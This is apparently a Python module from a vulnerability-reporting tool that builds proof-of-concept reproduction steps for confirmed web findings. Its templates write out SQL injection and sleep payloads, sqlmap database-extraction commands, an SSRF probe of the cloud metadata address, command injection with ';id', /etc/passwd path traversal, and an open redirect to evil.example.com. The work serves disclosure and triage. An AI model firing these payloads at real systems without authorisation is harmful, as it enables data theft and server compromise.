"""
PoC Generator — produces copy-paste reproducible proof-of-concept scripts.

Every submitted finding gets a PoC that a triager can run to verify:
1. Impact summary (one line)
2. Prerequisites (tools needed)
3. Reproduction steps (numbered)
4. Curl/Python command(s)
5. Expected output

This replaces the LLM-based PoC generation with deterministic, template-based PoCs
that always work because they're built from the validator's proof data.
"""
import logging
from typing import Any, Dict, Optional
from urllib.parse import quote

logger = logging.getLogger(__name__)


def generate_poc(
    finding: Dict[str, Any],
    category: str,
    validator_proof: Dict[str, Any],
    escalation_result=None,
) -> Dict[str, str]:
    """Generate a deterministic PoC from validator proof data.

    Returns dict with:
        - poc_script: Executable curl/python command
        - steps_to_reproduce: Numbered markdown steps
        - impact_statement: One-line impact summary
    """
    generators = {
        "xss": _poc_xss,
        "sqli": _poc_sqli,
        "ssrf": _poc_ssrf,
        "ssti": _poc_ssti,
        "redirect": _poc_redirect,
        "rce": _poc_rce,
        "lfi": _poc_lfi,
        "auth": _poc_auth,
    }

    generator = generators.get(category)
    if not generator:
        return {
            "poc_script": "",
            "steps_to_reproduce": "Validator-confirmed finding. See exploit evidence for details.",
            "impact_statement": finding.get("title", "Vulnerability confirmed"),
        }

    try:
        return generator(finding, validator_proof, escalation_result)
    except Exception as e:
        logger.warning("PoC generation failed for %s: %s", category, e)
        return {
            "poc_script": "",
            "steps_to_reproduce": f"Validator confirmed this {category} vulnerability. Manual PoC generation failed.",
            "impact_statement": finding.get("title", "Vulnerability confirmed"),
        }


def _poc_xss(finding, proof, escalation):
    url = proof.get("exploit_url", finding.get("url", ""))
    method = proof.get("trigger_method", "alert")
    message = proof.get("xss_message", "")

    poc_script = f'curl -s "{url}" | grep -o "xss\\|alert\\|<script"'

    steps = f"""## Proof of Concept: Cross-Site Scripting (XSS)

1. Open the following URL in a browser:
   ```
   {url}
   ```

2. Observe that a JavaScript `{method}()` dialog appears with message: `{message}`

3. This confirms arbitrary JavaScript execution in the victim's browser context.

### Automated Verification
```bash
# Install Playwright: pip install playwright && playwright install chromium
python3 -c "
from playwright.sync_api import sync_playwright
with sync_playwright() as p:
    browser = p.chromium.launch(headless=True)
    page = browser.new_page()
    triggered = False
    page.on('dialog', lambda d: (globals().update(triggered=True), d.dismiss()))
    page.goto('{url}', timeout=15000)
    page.wait_for_timeout(3000)
    print('XSS CONFIRMED' if triggered else 'XSS NOT TRIGGERED')
    browser.close()
"
```"""

    impact = f"XSS — JavaScript `{method}()` executes in victim's browser, enabling session hijack and data theft"

    return {
        "poc_script": poc_script,
        "steps_to_reproduce": steps,
        "impact_statement": impact,
    }


def _poc_sqli(finding, proof, escalation):
    url = finding.get("affected_url") or finding.get("url", "")
    param = finding.get("vulnerable_parameter", "unknown")

    if proof.get("boolean_differential"):
        true_len = proof.get("boolean_true_avg_len", 0)
        false_len = proof.get("boolean_false_avg_len", 0)
        diff_pct = proof.get("boolean_diff_pct", 0)

        steps = f"""## Proof of Concept: SQL Injection (Boolean-based Blind)

1. Send a TRUE condition request:
   ```bash
   curl -s "{url}" -G --data-urlencode "{param}=' OR '1'='1"
   ```
   Response length: ~{true_len} bytes

2. Send a FALSE condition request:
   ```bash
   curl -s "{url}" -G --data-urlencode "{param}=' AND '1'='2"
   ```
   Response length: ~{false_len} bytes

3. The {diff_pct}% difference in response length confirms boolean-based blind SQL injection.
   An attacker can extract the entire database contents one bit at a time.

### Automated Extraction
```bash
sqlmap -u "{url}" -p "{param}" --batch --dbs
```"""
        impact = f"Boolean-blind SQLi in parameter `{param}` — full database extraction possible"

    elif proof.get("time_based"):
        delays = proof.get("delay_seconds", [])
        steps = f"""## Proof of Concept: SQL Injection (Time-based Blind)

1. Send a normal request and measure response time:
   ```bash
   time curl -s "{url}"
   ```

2. Send a SLEEP injection:
   ```bash
   time curl -s "{url}" -G --data-urlencode "{param}=' OR SLEEP(3)--"
   ```
   Response delayed by {delays[0] if delays else 3}s (vs normal <1s)

3. Repeated {len(delays)} times with consistent delay, confirming time-based blind SQLi.

### Automated Extraction
```bash
sqlmap -u "{url}" -p "{param}" --batch --technique=T --dbs
```"""
        impact = f"Time-blind SQLi in parameter `{param}` — database extraction via timing oracle"

    elif proof.get("error_based") or proof.get("sql_error_detected"):
        payload = proof.get("error_payload", "'")
        steps = f"""## Proof of Concept: SQL Injection (Error-based)

1. Inject a single quote to trigger SQL error:
   ```bash
   curl -s "{url}" -G --data-urlencode "{param}={payload}"
   ```

2. Observe SQL error message in response (database type and query structure revealed).

### Automated Extraction
```bash
sqlmap -u "{url}" -p "{param}" --batch --dbs
```"""
        impact = f"Error-based SQLi in parameter `{param}` — database structure exposed via error messages"

    else:
        steps = f"SQL injection confirmed in parameter `{param}` at `{url}`."
        impact = f"SQL injection in parameter `{param}`"

    return {
        "poc_script": f'sqlmap -u "{url}" -p "{param}" --batch --dbs',
        "steps_to_reproduce": steps,
        "impact_statement": impact,
    }


def _poc_ssrf(finding, proof, escalation):
    url = finding.get("affected_url") or finding.get("url", "")
    probe = proof.get("probe_url", "http://169.254.169.254/latest/meta-data/")

    steps = f"""## Proof of Concept: Server-Side Request Forgery (SSRF)

1. Send a request with internal URL payload:
   ```bash
   curl -s "{url}" -G --data-urlencode "url={probe}"
   ```

2. The response contains internal data that should not be accessible from outside:
   ```
   {proof.get('response_excerpt', '[internal data]')[:300]}
   ```

3. This confirms the server makes requests to attacker-controlled URLs, enabling:
   - Cloud metadata theft (AWS/GCP/Azure credentials)
   - Internal network scanning
   - Access to internal services"""

    impact = proof.get("internal_data_leaked") and \
        "SSRF with cloud metadata/internal data leak — credential theft possible" or \
        "SSRF confirmed — internal network accessible from target server"

    return {
        "poc_script": f'curl -s "{url}" --data-urlencode "url={probe}"',
        "steps_to_reproduce": steps,
        "impact_statement": impact,
    }


def _poc_ssti(finding, proof, escalation):
    url = finding.get("affected_url") or finding.get("url", "")
    payload = proof.get("payload", "{{7*7}}")
    expected = proof.get("expected_result", "49")
    engine = proof.get("engine_hint", "unknown")

    steps = f"""## Proof of Concept: Server-Side Template Injection (SSTI)

1. Inject template expression:
   ```bash
   curl -s "{url}" -G --data-urlencode "name={payload}"
   ```

2. The response contains `{expected}` — the server evaluated the expression server-side.
   Template engine: **{engine}**

3. This proves arbitrary code execution on the server. An attacker can:
   - Read files: `{{{{config}}}}`
   - Execute commands: engine-specific RCE payloads
   - Compromise the server completely"""

    impact = f"SSTI in {engine} — server-side code execution via template injection"

    return {
        "poc_script": f'curl -s "{url}" --data-urlencode "name={payload}"',
        "steps_to_reproduce": steps,
        "impact_statement": impact,
    }


def _poc_redirect(finding, proof, escalation):
    url = finding.get("affected_url") or finding.get("url", "")
    location = proof.get("redirect_location", "")
    param = proof.get("parameter", "url")

    steps = f"""## Proof of Concept: Open Redirect

1. Visit the following URL:
   ```bash
   curl -v "{url}" -G --data-urlencode "{param}=https://evil.example.com/phish"
   ```

2. The server responds with:
   ```
   HTTP {proof.get('redirect_status', 302)}
   Location: {location}
   ```

3. The victim is redirected to an attacker-controlled domain, enabling:
   - Phishing attacks using the trusted domain
   - OAuth token interception (if on auth flow)"""

    impact = "Open redirect — trusted domain can redirect users to attacker-controlled phishing pages"

    return {
        "poc_script": f'curl -v "{url}" --data-urlencode "{param}=https://evil.example.com"',
        "steps_to_reproduce": steps,
        "impact_statement": impact,
    }


def _poc_rce(finding, proof, escalation):
    url = finding.get("affected_url") or finding.get("url", "")
    payload = proof.get("payload", ";id")

    if proof.get("command_output"):
        steps = f"""## Proof of Concept: Remote Code Execution

1. Inject OS command:
   ```bash
   curl -s "{url}" -G --data-urlencode "cmd={payload}"
   ```

2. The response contains command output (`{proof.get('expected', 'uid=')}`),
   confirming arbitrary command execution on the server.

3. This allows complete server compromise:
   - Read/write any file
   - Access databases
   - Pivot to internal network"""
    else:
        delays = proof.get("delays", [3])
        steps = f"""## Proof of Concept: Remote Code Execution (Time-based)

1. Inject sleep command:
   ```bash
   time curl -s "{url}" -G --data-urlencode "cmd={payload}"
   ```

2. Response delayed by {delays[0]}s, confirming command execution.
   Repeated for consistency."""

    impact = "Remote code execution — full server compromise via OS command injection"

    return {
        "poc_script": f'curl -s "{url}" --data-urlencode "cmd={payload}"',
        "steps_to_reproduce": steps,
        "impact_statement": impact,
    }


def _poc_lfi(finding, proof, escalation):
    url = finding.get("affected_url") or finding.get("url", "")
    param = proof.get("parameter", "file")
    traversal = proof.get("traversal_payload", "../../../etc/passwd")
    filepath = proof.get("file_path", "/etc/passwd")

    steps = f"""## Proof of Concept: Local File Inclusion / Path Traversal

1. Request file via path traversal:
   ```bash
   curl -s "{url}" -G --data-urlencode "{param}={traversal}"
   ```

2. The response contains the contents of `{filepath}`:
   ```
   {proof.get('response_excerpt', 'root:x:0:0:root:/root:/bin/bash')[:200]}
   ```

3. An attacker can read arbitrary files from the server:
   - Configuration files (database passwords, API keys)
   - Source code
   - System files (/etc/shadow with sufficient privileges)"""

    impact = f"Local file inclusion — arbitrary file read via path traversal ({filepath} confirmed)"

    return {
        "poc_script": f'curl -s "{url}" --data-urlencode "{param}={traversal}"',
        "steps_to_reproduce": steps,
        "impact_statement": impact,
    }


def _poc_auth(finding, proof, escalation):
    url = finding.get("affected_url") or finding.get("url", "")

    if proof.get("idor_confirmed"):
        orig_id = proof.get("original_id", "N")
        other_id = proof.get("accessed_id", "N+1")
        steps = f"""## Proof of Concept: Insecure Direct Object Reference (IDOR)

1. Access your own resource (ID {orig_id}):
   ```bash
   curl -s "{url}"
   ```

2. Change the ID to another user's resource (ID {other_id}):
   ```bash
   curl -s "{url.replace(str(orig_id), str(other_id))}"
   ```

3. The response contains another user's data without authorization check:
   ```
   {proof.get('response_excerpt', '[user data]')[:200]}
   ```"""
        impact = "IDOR — unauthorized access to other users' data by modifying resource ID"
    else:
        steps = f"""## Proof of Concept: Authentication Bypass

1. Access protected endpoint without authentication:
   ```bash
   curl -s "{url}"
   ```

2. Response returns HTTP {proof.get('no_auth_status', 200)} with sensitive data
   instead of 401/403 access denied.

   ```
   {proof.get('response_excerpt', '[sensitive data]')[:200]}
   ```"""
        impact = "Authentication bypass — sensitive data accessible without credentials"

    return {
        "poc_script": f'curl -s "{url}"',
        "steps_to_reproduce": steps,
        "impact_statement": impact,
    }
